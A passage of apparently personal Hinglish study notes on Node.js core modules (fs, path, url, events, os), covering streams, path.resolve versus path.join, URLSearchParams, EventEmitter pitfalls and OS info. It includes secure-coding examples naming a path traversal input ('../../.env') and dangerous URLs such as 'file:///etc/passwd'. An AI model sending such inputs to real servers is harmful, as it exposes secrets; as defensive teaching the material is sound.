entries.forEach((e) => console.log(e.name, e.isDirectory() ? '📁' : '📄'));
🔄 Copy, rename/move, delete
await fs.copyFile('a.txt', 'backup/a.txt');
await fs.rename('old.txt', 'new.txt');                    // rename YA move dono
await fs.unlink('new.txt');                               // file delete
await fs.rm('temp', { recursive: true, force: true });    // folder + andar sab delete ⚠️
ℹ️ File ki info: stat
const s = await fs.stat(file);
s.size;           // bytes
s.isFile();       // true
s.isDirectory();  // false
s.mtime;          // last modified time
s.birthtime;      // kab bani
❓ File hai ya nahi?
// ✅ Async tareeka
async function exists(p) {
  try { await fs.access(p); return true; }
  catch { return false; }
}

// ✅ Sync, aur yeh chalta hai (startup ke liye)
require('node:fs').existsSync(file);
⚠️ Race condition trap (interview point 🏆):

// ❌ "Check then act": check aur read ke beech koi file delete kar sakta hai
if (await exists(file)) {
  const data = await fs.readFile(file, 'utf8');
}

// ✅ Seedha karo, aur error sambhalo
try {
  const data = await fs.readFile(file, 'utf8');
} catch (err) {
  if (err.code === 'ENOENT') console.log('File nahi mili');
  else throw err;
}


catch (err) {
  console.log(err.code, err.path, err.message);
}
4. JSON file padhna/likhna (real project pattern)
const fs = require('node:fs/promises');
const path = require('node:path');
const DB = path.join(__dirname, 'users.json');

async function readUsers() {
  try {
    return JSON.parse(await fs.readFile(DB, 'utf8'));
  } catch (err) {
    if (err.code === 'ENOENT') return [];     // file nahi to khaali list
    throw err;
  }
}

async function addUser(user) {
  const users = await readUsers();
  users.push(user);
  await fs.writeFile(DB, JSON.stringify(users, null, 2));   // 2 = pretty format
}

await addUser({ id: 1, name: 'Vinay' });
5. 🌊 Badi files: readFile nahi, Streams
readFile poori file RAM mein laata hai. 2 GB ka video → 2 GB RAM → crash ho sakta hai 💥.
Stream file ko chhote tukdon (chunks, default 64 KB) mein padhta hai:

const fs = require('node:fs');
const { pipeline } = require('node:stream/promises');

// Copy: memory sirf ~64 KB, file chahe 10 GB ho
await pipeline(
  fs.createReadStream('big-video.mp4'),
  fs.createWriteStream('copy.mp4')
);

// Line by line padhna (badi log file)
const readline = require('node:readline');
const rl = readline.createInterface({ input: fs.createReadStream('app.log') });
for await (const line of rl) {
  if (line.includes('ERROR')) console.log(line);
}

// HTTP se file bhejna
http.createServer((req, res) => {
  fs.createReadStream('video.mp4').pipe(res);   // user ko streaming
});


6. 🆕 File handle (low-level control)

Ek file pe bahut saare operations karne ho to baar baar kholne ki jagah ek baar kholo:

const fs = require('node:fs/promises');

const fh = await fs.open('data.bin', 'r');     // file descriptor khula
try {
  const buf = Buffer.alloc(100);
  await fh.read(buf, 0, 100, 0);                // sirf pehle 100 bytes
  console.log(buf.toString());
} finally {
  await fh.close();                             // ⚠️ hamesha band karo (warna EMFILE)
}
7. 👀 File pe nazar rakhna: watch
const fs = require('node:fs');
fs.watch('config.json', (event, filename) => {
  console.log(`${filename} ${event} hui`);      // 'change' / 'rename'
});

nodemon jaise tools isi idea pe chalte hain (file badli to server restart). Note: fs.watch ka behaviour har OS pe thoda alag hota hai, isliye bade tools chokidar library use karte hain.


Path traversal security example:

// ❌ Khatarnak: user ?file=../../.env bhej ke secrets padh sakta hai
fs.readFile(path.join(UPLOADS, req.query.file));

// ✅ Safe
const safe = path.resolve(UPLOADS, req.query.file);
if (!safe.startsWith(UPLOADS + path.sep)) return res.status(400).send('Invalid path');



path.resolve() diye gaye path ke tukdon ko jodke hamesha ek absolute path (poora path, drive ya root se shuru) banata hai. Jaise: C:\Users\priti\project\data\file.txt.

const path = require('node:path');

path.resolve('data', 'file.txt');
// C:\Users\priti\Claude Code\Node.js\data\file.txt   ← poora path, chahe aapne sirf 'data' diya


Kaam kaise karta hai: 3 rules
Rule 1: Right se left padhta hai, jab tak absolute path na mil jaaye
path.resolve('/a', 'b', 'c');      // '\a\b\c'   (Windows pe: 'C:\a\b\c')
path.resolve('/a', '/b', 'c');     // '\b\c'     ← '/b' absolute hai, to '/a' IGNORE ho gaya
path.resolve('/a', 'b', '/c');     // '\c'       ← sabse right wala absolute mila, baaki sab ignore
Isko aise socho: right se cd karte hue chalo, aur jaise hi koi “root” path mile, ruk jaao.

Yeh bilkul terminal mein cd jaisa hai:

path.resolve('/a', 'b', 'c')
= cd /a
  cd b
  cd c
  pwd   → /a/b/c
Rule 2: Absolute path nahi mila, to current working directory aage jod deta hai
// Maan lo terminal mein aap C:\Users\priti\project mein ho
path.resolve('src', 'app.js');   // C:\Users\priti\project\src\app.js
path.resolve();                  // C:\Users\priti\project   (sirf cwd)
path.resolve('.');               // C:\Users\priti\project
⚠️ Yeh process.cwd() hai, yaani jis folder se aapne node chalaya. Yeh file ka folder nahi hai. (Neeche trap dekho.)

Rule 3: Path ko saaf (normalize) karta hai
path.resolve('/a/b', '../c');       // '\a\c'     ← '..' = ek folder upar
path.resolve('/a/b', './c');        // '\a\b\c'   ← '.' = yahi folder
path.resolve('/a//b///c/');         // '\a\b\c'   ← extra slashes aur end ka slash hata diya


path.resolve vs path.join (interview favorite 🏆)
	path.join()	path.resolve()
Kya karta hai	Tukdon ko jodta hai	Absolute path banata hai
Result	Relative bhi ho sakta hai	Hamesha absolute
cwd jodta hai?	❌ Nahi	✅ Haan (agar absolute na mile)
Beech mein / wala tukda	Normal tukda maan ke jodta hai	Wahan se reset ho jaata hai
path.join('a', 'b');          // 'a\b'                          (relative)
path.resolve('a', 'b');       // 'C:\...\project\a\b'           (absolute)

path.join('/a', '/b', 'c');   // '\a\b\c'   ← '/b' ko bhi bas joda
path.resolve('/a', '/b', 'c');// '\b\c'     ← '/b' se reset

path.join('a', '..', 'b');    // 'b'
path.resolve('a', '..', 'b'); // 'C:\...\project\b'

Kab kya use karein:

Bas tukde jodne hain, aur pehle se __dirname diya hai → path.join(__dirname, 'data')
Pakka absolute path chahiye, ya user ke diye path ko normalize karna hai → path.resolve(...)

path.join(__dirname, 'x') aur path.resolve(__dirname, 'x') lagbhag same result dete hain, kyunki __dirname already absolute hai.


3. ⚠️ Sabse bada trap: cwd vs __dirname
C:\project\
├── data\config.json
└── src\
    └── app.js
// src/app.js
console.log(path.resolve('data/config.json'));
console.log(path.resolve(__dirname, '../data/config.json'));
C:\project se chalaya:

node src/app.js
C:\project\data\config.json   ✅ (cwd = C:\project)
C:\project\data\config.json   ✅
C:\project\src se chalaya:

cd src; node app.js
C:\project\src\data\config.json   ❌ galat! (cwd badal gaya)
C:\project\data\config.json       ✅ (__dirname file ke saath fix hai)
Rule: apne project ki files ke liye path hamesha __dirname se shuru karo. Sirf path.resolve('x') likhoge to result is baat pe depend karega ki user ne node kahan se chalaya.

Kab cwd sahi hai? CLI tools mein, jahan user ka diya path uske current folder ke hisaab se hona chahiye:

node mytool.js ./report.txt
const target = path.resolve(process.argv[2]);   // user ke folder ke hisaab se ✅


4. Real use: path traversal se bachna 🔐

fs wale topic mein yeh dekha tha:

const UPLOADS = path.resolve(__dirname, 'uploads');

app.get('/download', (req, res) => {
  const requested = path.resolve(UPLOADS, req.query.file);
  //  file=photo.jpg      → C:\app\uploads\photo.jpg  ✅
  //  file=../../.env     → C:\.env                    🔓 resolve ne '..' saaf kar diya

  if (!requested.startsWith(UPLOADS + path.sep)) {
    return res.status(400).send('Invalid path');   // ✅ uploads ke bahar gaya → block
  }
  res.sendFile(requested);
});

path.resolve .. ko pehle hi calculate kar deta hai, isliye startsWith check asli final location pe hota hai.
```

# path module
The path module is a built-in Node.js module used to work with and manipulate file and directory paths in a platform-independent way.
```js
const path = require("path");

const filePath = path.join("users", "data", "user.json");

console.log(filePath);//users\data\user.json

path.join()
path.basename()
path.dirname()
path.extname()
path.resolve()

const file = "/app/users/data.json";

console.log(path.basename(file)); // data.json
console.log(path.dirname(file));  // /app/users
console.log(path.extname(file));  // .json


 path.join(): tukde jodo + saaf karo
path.join('src', 'routes', 'user.js');     // 'src\routes\user.js'
path.join('src', '..', 'lib', 'db.js');    // 'lib\db.js'       ← '..' calculate kiya
path.join('a//', '/b', 'c/');              // 'a\b\c\'          ← extra slashes saaf
path.join(__dirname, 'public');            // poora absolute path
📍 path.resolve(): hamesha absolute path
path.resolve('src', 'app.js');             // 'C:\...\cwd\src\app.js'
path.resolve('/a', '/b', 'c');             // '\b\c' ← right se left, absolute mila to ruko
(Detail mein pichhle topic mein dekha: right se cd karte jao, aur absolute na mile to cwd jodo.)

🧹 path.normalize(): ek path ko saaf karo
path.normalize('C:\\app\\src\\..\\.\\lib\\\\db.js');   // 'C:\app\lib\db.js'
path.normalize('/a/b/../c//d/');                        // '\a\c\d\' (Windows pe)
join jaisa, lekin sirf ek path saaf karta hai, kuch jodta nahi.

📄 path.basename(): sirf file ka naam
path.basename('C:\\app\\uploads\\photo.jpg');           // 'photo.jpg'
path.basename('C:\\app\\uploads\\photo.jpg', '.jpg');   // 'photo'  ← extension hatao
path.basename('C:\\app\\uploads\\');                    // 'uploads' (last part)
📁 path.dirname(): file ka folder
path.dirname('C:\\app\\uploads\\photo.jpg');   // 'C:\app\uploads'
path.dirname(__filename) === __dirname;        // true
🏷️ path.extname(): extension
path.extname('photo.jpg');        // '.jpg'
path.extname('archive.tar.gz');   // '.gz'   ← sirf LAST extension
path.extname('README');           // ''      (extension nahi)
path.extname('.env');             // ''      ⚠️ dot se shuru = hidden file ka naam, extension nahi
🧩 path.parse(): poora path tod do
path.parse('C:\\app\\uploads\\photo.jpg');
// {
//   root: 'C:\\',
//   dir:  'C:\\app\\uploads',
//   base: 'photo.jpg',
//   name: 'photo',
//   ext:  '.jpg'
// }
🔧 path.format(): parse ka ulta (object → path)
path.format({ dir: 'C:\\app\\uploads', name: 'photo', ext: '.png' });
// 'C:\app\uploads\photo.png'
↔️ path.relative(): ek jagah se doosri tak ka rasta
path.relative('C:\\app\\src\\routes', 'C:\\app\\public\\logo.png');
// '..\..\public\logo.png'
✅ path.isAbsolute()
path.isAbsolute('C:\\app');   // true
path.isAbsolute('./app');     // false
⚙️ Properties
path.sep;         // '\' Windows pe, '/' Linux/Mac pe
path.delimiter;   // ';' Windows pe, ':' Linux/Mac pe  (PATH env variable ke liye)

process.env.PATH.split(path.delimiter);   // saare PATH folders ki list
3. 🆕 path.posix aur path.win32
Kisi specific OS ka style chahiye, chahe aap kisi bhi OS pe ho:

path.posix.join('a', 'b');   // 'a/b'   ← Windows pe bhi forward slash
path.win32.join('a', 'b');   // 'a\b'   ← Linux pe bhi backslash
Real use: URLs, S3 keys, ya ZIP files ke andar ke paths hamesha / wale hone chahiye:

const s3Key = path.posix.join('users', userId, 'avatar.png');   // 'users/42/avatar.png' ✅
// path.join use karte to Windows pe 'users\42\avatar.png' ban jaata ❌
4. ES Modules mein __dirname?
// ESM (.mjs / "type": "module")
import path from 'node:path';

const __dirname = import.meta.dirname;   // Node 20.11+
const file = path.join(__dirname, 'data', 'users.json');
Purane Node mein:

import { fileURLToPath } from 'node:url';
const __dirname = path.dirname(fileURLToPath(import.meta.url));
fileURLToPath zaroori hai kyunki import.meta.url ek URL hai (file:///C:/...), path nahi. Isme space %20 ban jaata hai, jaise aapke Claude%20Code folder mein hua tha.

5. Real-project examples
a) Uploaded file ka extension check + naya safe naam

const crypto = require('node:crypto');
const ALLOWED = ['.jpg', '.jpeg', '.png', '.webp'];

function makeSafeName(originalName) {
  const ext = path.extname(originalName).toLowerCase();   // 'Photo.JPG' → '.jpg'
  if (!ALLOWED.includes(ext)) throw new Error('File type not allowed');
  return crypto.randomUUID() + ext;                       // 'a1b2c3...jpg'
}

const savePath = path.join(__dirname, 'uploads', makeSafeName('Photo.JPG'));
b) Extension badalna (report.csv → report.json)

const { dir, name } = path.parse('C:\\data\\report.csv');
const out = path.format({ dir, name, ext: '.json' });   // 'C:\data\report.json'
c) Express mein static folder

app.use(express.static(path.join(__dirname, 'public')));
app.set('views', path.join(__dirname, 'views'));
d) Path traversal se bachna (resolve + sep)

const UPLOADS = path.resolve(__dirname, 'uploads');
const target = path.resolve(UPLOADS, userInput);
if (!target.startsWith(UPLOADS + path.sep)) throw new Error('Invalid path');
```
# url module
The Node.js url module provides utilities for parsing and manipulating URLs and accessing components such as hostname, pathname, and query parameters.

```js
const { URL } = require("url");

const myUrl = new URL(
  "https://example.com/users?id=10&name=priti"
);

console.log(myUrl.hostname);
console.log(myUrl.pathname);
console.log(myUrl.searchParams.get("id"));
// example.com
// /users
// 10


URL module web addresses (URLs) ko todne, padhne, banane aur badalne ke tools deta hai. Iska main hissa URL class aur URLSearchParams hain. Dono global hain, to require karne ki bhi zarurat nahi.

const myUrl = new URL('https://shop.com/products?category=shoes&page=2');
myUrl.hostname;                       // 'shop.com'
myUrl.searchParams.get('category');   // 'shoes'

Yeh WHATWG URL standard follow karta hai, yaani bilkul wahi API jo browser mein hai. React mein jo new URL() use karte ho, Node mein bhi same chalta hai. 🎯


  https://vipin:secret123@shop.example.com:8080/products/shoes?color=red&size=9#reviews
  └─┬──┘   └─┬─┘ └───┬───┘ └──────┬───────┘└┬─┘└──────┬─────┘└────────┬─────┘└──┬───┘
 protocol username password    hostname     port   pathname          search      hash
                               └──────────┬──────────┘
                                                 host
  └───────────────────┬──────────────────────────────┘
                    origin (protocol + host, bina username/password ke)



const u = new URL('https://vinay:secret123@shop.example.com:8080/products/shoes?color=red&size=9#reviews');

u.href;       // poora URL
u.protocol;   // 'https:'
u.username;   // 'vinay'
u.password;   // 'secret123'
u.host;       // 'shop.example.com:8080'
u.hostname;   // 'shop.example.com'
u.port;       // '8080'        ⚠️ string hai, number nahi
u.origin;     // 'https://shop.example.com:8080'
u.pathname;   // '/products/shoes'
u.search;     // '?color=red&size=9'
u.hash;       // '#reviews'
u.searchParams;   // URLSearchParams object
Note: default port (https ka 443, http ka 80) ho to u.port khaali string '' deta hai.

2. Query string: URLSearchParams 🔍
const u = new URL('https://shop.com/search?q=nike+shoes&tag=sale&tag=new&page=2');
const p = u.searchParams;

p.get('q');         // 'nike shoes'          ← '+' ko space bana diya (decode)
p.get('page');      // '2'                   ⚠️ hamesha STRING
p.get('missing');   // null
p.getAll('tag');    // ['sale', 'new']       ← same key kai baar
p.has('tag');       // true

p.set('page', '3');        // badlo (ya naya jodo)
p.append('tag', 'hot');    // ek aur value jodo
p.delete('q');             // hatao
p.sort();                  // keys alphabetical (caching ke liye useful)

u.href;   // URL khud update ho gaya ✅
// 'https://shop.com/search?page=3&tag=sale&tag=new&tag=hot'
Loop karna aur object banana:

for (const [key, value] of p) console.log(key, value);
Object.fromEntries(p);   // { page: '3', tag: 'hot' } ⚠️ duplicate keys mein sirf LAST bachti hai
Akele bhi use kar sakte ho:

const qs = new URLSearchParams({ q: 'red shoes', page: 1 });
qs.toString();   // 'q=red+shoes&page=1'
3. Safe URL banana (encoding khud hota hai) 🔐
// ❌ String jodna: special characters URL tod dete hain
const bad = 'https://api.com/search?q=' + 'tom & jerry';
// 'https://api.com/search?q=tom & jerry' → '&' ne naya parameter shuru kar diya ❌

// ✅ URL + searchParams: encoding khud hoti hai
const url = new URL('https://api.com/search');
url.searchParams.set('q', 'tom & jerry');
url.searchParams.set('lang', 'हिंदी');
url.href;
// 'https://api.com/search?q=tom+%26+jerry&lang=%E0%A4%B9...' ✅
Isliye API calls mein URL hamesha aise banao:

const url = new URL('/users', process.env.API_BASE);
url.searchParams.set('limit', 20);
const res = await fetch(url);     // fetch URL object directly leta hai
4. Relative URL resolve karna (base ke saath)
new URL(relative, base), browser ke links jaisa:

new URL('/about', 'https://site.com/blog/post-1').href;     // 'https://site.com/about'
new URL('post-2', 'https://site.com/blog/post-1').href;     // 'https://site.com/blog/post-2'
new URL('../img/a.png', 'https://site.com/blog/x/').href;   // 'https://site.com/blog/img/a.png'
new URL('https://other.com', 'https://site.com').href;      // 'https://other.com/' (base ignore)
Real use: web scraping mein page ke relative links ko poore URLs mein badalna.

5. Validation: galat URL pe error ⚠️
new URL('not a url');   // ❌ TypeError: Invalid URL

// ✅ try/catch
function isValidUrl(str) {
  try { new URL(str); return true; }
  catch { return false; }
}

// ✅ Naya tareeka (Node 19.9+)
URL.canParse('https://site.com');   // true
URL.canParse('hello');              // false
Security check: user ke diye URL mein sirf http/https allow karo:

const u = new URL(userInput);
if (!['http:', 'https:'].includes(u.protocol)) throw new Error('Invalid protocol');
// warna 'javascript:alert(1)' ya 'file:///etc/passwd' jaise khatarnak URLs aa sakte hain
6. HTTP server mein req.url parse karna
req.url mein sirf path + query hota hai (/products?page=2), poora URL nahi. Isliye base dena padta hai:

const http = require('node:http');

http.createServer((req, res) => {
  const url = new URL(req.url, `http://${req.headers.host}`);

  if (url.pathname === '/products') {
    const page = Number(url.searchParams.get('page') ?? 1);   // string → number
    const category = url.searchParams.get('category') ?? 'all';
    return res.end(JSON.stringify({ page, category }));
  }
  res.statusCode = 404;
  res.end('Not found');
}).listen(3000);
GET http://localhost:3000/products?page=2&category=shoes
→ {"page":2,"category":"shoes"}
Express mein yahi kaam req.query aur req.path already kar dete hain:

app.get('/products', (req, res) => res.json(req.query));   // { page: '2', category: 'shoes' }
7. require('node:url') kab chahiye?
URL aur URLSearchParams global hain, lekin module mein kuch helpers bhi hain:

const { fileURLToPath, pathToFileURL } = require('node:url');

fileURLToPath('file:///C:/Users/priti/Claude%20Code/app.js');
// 'C:\Users\priti\Claude Code\app.js'   ← ESM mein __dirname banane ke liye

pathToFileURL('C:\\Users\\priti\\Claude Code\\app.js').href;
// 'file:///C:/Users/priti/Claude%20Code/app.js'   ← dynamic import() ke liye Windows pe zaroori
// Windows pe absolute path se dynamic import
await import(pathToFileURL('C:\\project\\plugin.js').href);   // ✅
await import('C:\\project\\plugin.js');                       // ❌ ERR_UNSUPPORTED_ESM_URL_SCHEME
8. ⚠️ Legacy API: url.parse() (mat use karo)
Purane code mein dikhega:

const url = require('node:url');
url.parse('https://shop.com/a?x=1', true).query;   // { x: '1' }
Node docs isse deprecated kehte hain, kyunki yeh kuch tricky URLs ko galat parse karta hai, jisse security bugs (hostname spoofing) ho sakte hain. Hamesha new URL() use karo.

❌ Legacy	✅ Modern
url.parse(str)	new URL(str)
url.parse(str, true).query	new URL(str).searchParams
querystring.parse(s)	new URLSearchParams(s)
url.resolve(base, rel)	new URL(rel, base).href

```




# events - EventEmitter
The events module is a built-in Node.js module that provides the EventEmitter class for creating, listening to, and handling custom events.
```js
const EventEmitter = require("events");

const emitter = new EventEmitter();

emitter.on("login", (username) => {
  console.log(`${username} logged in`);
});

emitter.emit("login", "Priti");
// Priti logged in

emitter.on()
emitter.emit()
emitter.once()
emitter.off()

Node mein kaun kaun EventEmitter hai:

Object	Events
http.Server	request, connection, listening, close, error
req / res (streams)	data, end, finish, close, error
fs.ReadStream	open, data, end, close, error
process	exit, uncaughtException, unhandledRejection, SIGINT
net.Socket	connect, data, end, error
child_process	exit, message


Poora EventEmitter API
Listener jodna
bus.on('order', handler);               // har baar chalega
bus.addListener('order', handler);      // .on ka doosra naam (same)
bus.once('ready', handler);             // sirf PEHLI baar, phir khud hat jaata hai
bus.prependListener('order', handler);  // list mein SABSE AAGE jodo
bus.prependOnceListener('order', fn);   // aage + sirf ek baar
Event bhejna
bus.emit('order', { id: 101, total: 500 }, 'extra arg');   // kitne bhi arguments
// return: true agar koi listener tha, false agar nahi
Listener hatana
bus.off('order', handler);              // ek listener hatao (removeListener ka naya naam)
bus.removeAllListeners('order');        // us event ke saare
bus.removeAllListeners();               // SAB events ke saare ⚠️

⚠️ off ke liye SAME function reference chahiye:

bus.on('x', () => console.log('hi'));
bus.off('x', () => console.log('hi'));  // ❌ kaam nahi karega: alag function hai (alag address)

const handler = () => console.log('hi');
bus.on('x', handler);
bus.off('x', handler);                  // ✅
Jaankari lena
bus.listenerCount('order');   // kitne listeners
bus.listeners('order');       // listener functions ki array
bus.eventNames();             // ['order', 'ready', ...]
2. Order aur synchronous behaviour ⚡ (interview trap 🏆)

emit synchronous hai: saare listeners turant, jodne ke order mein, ek ke baad ek chalte hain.

const bus = new EventEmitter();
bus.on('x', () => console.log('2. listener A'));
bus.on('x', () => console.log('3. listener B'));
bus.prependListener('x', () => console.log('1. prepended'));

console.log('0. before emit');
bus.emit('x');
console.log('4. after emit');
0. before emit
1. prepended
2. listener A
3. listener B
4. after emit       ← emit ke saare listeners khatam hone ke BAAD

Matlab ek slow listener emit wali line ko bhi rok deta hai:

bus.on('x', () => { while (Date.now() < start + 3000) {} });   // 3 sec block
bus.emit('x');   // ⏸️ yahan 3 sec atka rahega

Async chahiye to listener ke andar kaam ko aage taalo:

bus.on('order', (order) => {
  setImmediate(() => sendEmail(order));   // emit ko block nahi karega
});
3. 'error' event: sabse khatarnak 💥

'error' special event hai. Agar emit hua aur koi listener nahi hai, to Node error throw kar deta hai, aur app crash ho jaati hai.

const bus = new EventEmitter();
bus.emit('error', new Error('DB down'));
// ❌ Uncaught Error: DB down → process crash
bus.on('error', (err) => console.error('Handled:', err.message));   // ✅ hamesha lagao
bus.emit('error', new Error('DB down'));                            // 'Handled: DB down'

Rule: kisi bhi EventEmitter (streams, sockets, servers) ke saath kaam karo to .on('error') zaroor lagao.

Apni class mein EventEmitter (real pattern) 🏗️
const EventEmitter = require('node:events');

class OrderService extends EventEmitter {
  placeOrder(order) {
    // ... DB mein save
    this.emit('order:placed', order);          // 📢 "order ho gaya"
    return order;
  }
  cancelOrder(id, reason) {
    this.emit('order:cancelled', { id, reason });
  }
}

const orders = new OrderService();

// Alag alag modules, ek doosre ko jaane bina, sun rahe hain
orders.on('order:placed', (o) => console.log(`📧 Email: order #${o.id} confirmed`));
orders.on('order:placed', (o) => console.log(`📦 Inventory: ${o.qty} kam kiya`));
orders.on('order:placed', (o) => console.log(`📊 Analytics: ₹${o.total} sale`));
orders.on('order:cancelled', ({ id }) => console.log(`💸 Refund started for #${id}`));
orders.on('error', (err) => console.error('OrderService error:', err));

orders.placeOrder({ id: 101, qty: 2, total: 999 });
📧 Email: order #101 confirmed
📦 Inventory: 2 kam kiya
📊 Analytics: ₹999 sale

Fayda: loose coupling. OrderService ko pata hi nahi ki email, inventory ya analytics exist karte hain. Kal SMS jodna ho, to bas ek naya on likho, OrderService ko chhoona hi nahi padega. Yeh Observer / Pub-Sub pattern hai.

Event naming tip: 'order:placed', 'user:signup' jaise namespace-style naam bade projects mein confusion kam karte hain.

5. this listener ke andar
class Shop extends EventEmitter { name = 'MyShop'; }
const shop = new Shop();

shop.on('open', function () {
  console.log(this.name);   // 'MyShop' ✅ normal function → this = emitter
});

shop.on('open', () => {
  console.log(this);        // ❌ emitter nahi: arrow function bahar ka this leta hai
});
shop.emit('open');
6. ⚠️ Memory leak warning: "MaxListenersExceeded" 🏆

Default limit: ek event pe 10 listeners. Isse zyada jodo to Node warning deta hai:

MaxListenersExceededWarning: Possible EventEmitter memory leak detected.
11 order listeners added to [OrderService]. Use emitter.setMaxListeners() to increase limit

Yeh asli bug ka sign hota hai, aksar aisa code:

// ❌ Har request pe NAYA listener jod diya, kabhi hataya nahi
app.get('/live', (req, res) => {
  bus.on('price', (p) => res.write(`data: ${p}\n\n`));
});
// 1000 requests = 1000 listeners → memory leak + band connections pe bhi likhne ki koshish 💥
// ✅ Connection band hote hi listener hatao
app.get('/live', (req, res) => {
  const onPrice = (p) => res.write(`data: ${p}\n\n`);
  bus.on('price', onPrice);
  req.on('close', () => bus.off('price', onPrice));   // cleanup
});

Agar sach mein zyada listeners chahiye (jaise ek shared event bus), tab limit badhao:

bus.setMaxListeners(50);

Pehle cleanup check karo, limit baad mein badhao.

7. Async patterns (modern) 🆕
events.once(): event ka Promise ki tarah wait
const { once } = require('node:events');

const server = http.createServer(handler).listen(3000);
await once(server, 'listening');        // jab tak server ready na ho, ruko
console.log('Server ready ✅');

const [data] = await once(emitter, 'result');   // event ke arguments array mein

Agar beech mein 'error' aaya to Promise reject ho jaata hai ✅. (Stream ke backpressure mein await once(out, 'drain') yahi tha.)

events.on(): har event ke liye for await
const { on } = require('node:events');

for await (const [order] of on(orders, 'order:placed')) {
  console.log('Naya order:', order.id);   // har event pe loop chalega
}
AbortSignal se cancel / timeout
const ac = new AbortController();
setTimeout(() => ac.abort(), 5000);       // 5 sec mein nahi aaya to chhod do

try {
  await once(emitter, 'done', { signal: ac.signal });
} catch (err) {
  if (err.name === 'AbortError') console.log('Timeout ⏰');
}
Async listener ke errors
bus.on('save', async (data) => {
  await db.insert(data);   // ⚠️ yeh fail hua to rejection kahin nahi jaata (unhandled)
});

// ✅ Option: captureRejections → async listener ki rejection 'error' event mein
const bus2 = new EventEmitter({ captureRejections: true });
bus2.on('save', async () => { throw new Error('DB fail'); });
bus2.on('error', (err) => console.error('Caught:', err.message));   // ✅ 'Caught: DB fail'
bus2.emit('save');
8. process ke important events 🛑
process.on('exit', (code) => {
  console.log('Exiting with', code);        // ⚠️ yahan sirf SYNC kaam chalta hai
});

process.on('SIGINT', async () => {          // Ctrl+C / docker stop
  console.log('Shutting down gracefully...');
  await server.close();
  await db.disconnect();
  process.exit(0);
});

process.on('unhandledRejection', (reason) => {
  console.error('Unhandled promise rejection:', reason);
});

process.on('uncaughtException', (err) => {
  console.error('Crash:', err);
  process.exit(1);                          // log karo, phir band karo (state kharab ho sakti hai)
});

Graceful shutdown production mein bahut important hai: band hone se pehle chal rahi requests poori karo, aur DB connections band karo.
```


# os module
The os module is a built-in Node.js module that provides information (CPU, memory, hostname, home directory,) and utilities related to the operating system and computer environment.

```js
const os = require("os");

console.log(os.platform());
console.log(os.arch());
console.log(os.cpus());
console.log(os.totalmem());
console.log(os.freemem());
// output 
// win32
// x64
// [CPU information...]
// 17179869184
// 8589934592
os.platform()
os.arch()
os.cpus()
os.totalmem()
os.freemem()
os.homedir()
os.hostname()


 os Node ka core module hai jo jis computer (ya server) pe app chal rahi hai, uski jaankari deta hai: OS kaunsa hai, CPU kitne hain, RAM kitni hai, home folder kahan hai, network kya hai, machine kitni der se chal rahi hai.

const os = require('node:os');
Browser JS aapke computer ki yeh sab info nahi de sakta (privacy aur security ki wajah se). Node mein os yeh deta hai.

1. System info: “kaunsi machine hai?”
os.platform();   // 'win32' | 'linux' | 'darwin' (macOS)   ← sabse zyada use
os.type();       // 'Windows_NT' | 'Linux' | 'Darwin'
os.release();    // OS version, jaise '10.0.26300'
os.version();    // 'Windows 11 Home Single Language'
os.arch();       // 'x64' | 'arm64'   (CPU architecture)
os.machine();    // 'x86_64' | 'arm64'
os.hostname();   // computer ka naam
os.uptime();     // machine kitne SECONDS se chal rahi hai (Node app nahi, poori machine)
⚠️ Trap: Windows 64-bit pe bhi os.platform() 'win32' hi deta hai. Yeh naam hai, bits nahi.

// Real use: OS ke hisaab se alag command
const cmd = os.platform() === 'win32' ? 'dir' : 'ls -la';
2. CPU info ⚙️
os.cpus().length;            // logical cores (aapki machine pe 16)
os.cpus()[0].model;          // 'Intel(R) Core(TM) i7-...'
os.cpus()[0].speed;          // MHz
os.availableParallelism();   // ✅ kitne kaam parallel chal sakte hain (Node 18.14+, recommended)
os.loadavg();                // [1, 5, 15 min ka load] → Linux/Mac pe; Windows pe hamesha [0, 0, 0] ⚠️
Real use 1: cluster mein utne processes jitne cores

const cluster = require('node:cluster');

if (cluster.isPrimary) {
  const n = os.availableParallelism();
  for (let i = 0; i < n; i++) cluster.fork();    // har core pe ek server process
} else {
  require('./server');
}
Real use 2: worker pool ka size

const pool = new WorkerPool('./worker.js', os.availableParallelism() - 1);   // 1 core main thread ke liye
3. Memory info 🧠
const GB = 1024 ** 3;
(os.totalmem() / GB).toFixed(1);   // total RAM, jaise '15.7'
(os.freemem()  / GB).toFixed(1);   // free RAM
⚠️ os vs process ka farak (interview point 🏆):

os.totalmem() / os.freemem()	process.memoryUsage()
Kiski memory	Poori machine ki	Sirf aapke Node process ki
Use	Server ka health	Memory leak dhoondhna
process.memoryUsage();
// { rss, heapTotal, heapUsed, external, arrayBuffers }  ← apni app ki
4. User aur folders 📁
os.homedir();    // 'C:\Users\priti'          (Linux: '/home/priti')
os.tmpdir();     // 'C:\Users\priti\AppData\Local\Temp'   (Linux: '/tmp')
os.userInfo();   // { username, homedir, shell, uid, gid }
Real use: temporary file safely banana

const fs = require('node:fs/promises');
const path = require('node:path');

const tempDir = await fs.mkdtemp(path.join(os.tmpdir(), 'myapp-'));   // 'C:\...\Temp\myapp-a1B2c3'
await fs.writeFile(path.join(tempDir, 'report.csv'), data);
// ... kaam ke baad
await fs.rm(tempDir, { recursive: true, force: true });
Real use: CLI tool ki config file

const configPath = path.join(os.homedir(), '.mytoolrc');   // C:\Users\priti\.mytoolrc
Kabhi C:\Users\priti hardcode mat karo. Doosre user ya server pe nahi chalega.

5. Network 🌐
os.networkInterfaces();
// {
//   'Wi-Fi': [ { address: '192.168.1.5', family: 'IPv4', internal: false, mac: '...' }, ... ],
//   'Loopback Pseudo-Interface 1': [ { address: '127.0.0.1', internal: true, ... } ]
// }
Real use: apna local IP dikhana (Vite ka “Network: http://192.168.x.x” yahi karta hai):

function getLocalIP() {
  for (const list of Object.values(os.networkInterfaces())) {
    for (const net of list) {
      if (net.family === 'IPv4' && !net.internal) return net.address;
    }
  }
  return 'localhost';
}
console.log(`Open on phone: http://${getLocalIP()}:3000`);
6. os.EOL: line ending ↵
os.EOL;   // '\r\n' Windows pe, '\n' Linux/Mac pe
const lines = ['name,age', 'Vinay,25', 'Raj,30'];
await fs.writeFile('users.csv', lines.join(os.EOL));   // har OS ke apne format mein
(Lekin agar file doosre systems ke saath share hogi, jaise APIs ya Git repos, to aksar '\n' fix rakhna better hota hai.)

7. Constants aur priority
os.constants.signals.SIGINT;     // 2   (Ctrl+C ka signal number)
os.constants.errno.ENOENT;       // error code numbers

os.getPriority();                // current process ki CPU priority
os.setPriority(10);              // background job ko kam priority do
8. Real project: /health endpoint 🩺
